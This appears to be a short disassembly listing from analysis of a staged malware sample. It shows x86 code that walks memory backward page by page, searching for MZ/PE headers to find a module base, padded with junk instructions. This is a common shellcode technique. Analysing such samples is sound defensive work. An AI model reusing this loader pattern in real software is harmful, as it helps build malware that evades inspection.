
var/t1490/stage3-analysis.pe:	file format coff-i386

Disassembly of section .window:

21159831 <.window>:
21159871: e9 0f 00 00 00               	jmp	0x21159885 <.window+0x54>

var/t1490/stage3-analysis.pe:	file format coff-i386

Disassembly of section .window:

21159831 <.window>:
21159885: 5b                           	popl	%ebx
21159886: 29 d0                        	subl	%edx, %eax
21159888: 8b df                        	movl	%edi, %ebx
2115988a: 25 00 f0 ff ff               	andl	$0xfffff000, %eax       # imm = 0xFFFFF000
2115988f: f5                           	cmc
21159890: 66 bb b4 44                  	movw	$0x44b4, %bx            # imm = 0x44B4
21159894: 89 d1                        	movl	%edx, %ecx
21159896: 31 ff                        	xorl	%edi, %edi
21159898: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%eax)         # imm = 0x5A4D
2115989d: 75 0e                        	jne	0x211598ad <.window+0x7c>
2115989f: 0f b7 50 3c                  	movzwl	0x3c(%eax), %edx
211598a3: 01 c2                        	addl	%eax, %edx
211598a5: 81 3a 50 45 00 00            	cmpl	$0x4550, (%edx)         # imm = 0x4550
211598ab: 74 08                        	je	0x211598b5 <.window+0x84>
211598ad: 2d 00 10 00 00               	subl	$0x1000, %eax           # imm = 0x1000
211598b2: 47                           	incl	%edi
211598b3: eb e3                        	jmp	0x21159898 <.window+0x67>
